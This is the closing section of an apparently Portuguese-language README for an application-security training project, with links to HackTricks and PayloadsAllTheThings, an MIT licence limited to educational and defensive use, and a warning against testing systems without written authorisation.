- [HackTricks Web Pentest](https://book.hacktricks.xyz/pentesting-web/)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) *(referência educacional)*

---

## Licença

MIT — Uso educacional e defensivo. Não use estas técnicas em sistemas sem autorização explícita por escrito.

---

> Construído para times de segurança, desenvolvedores e estudantes de AppSec.  
> Baseado em OWASP, CWE e pesquisa pública de segurança.
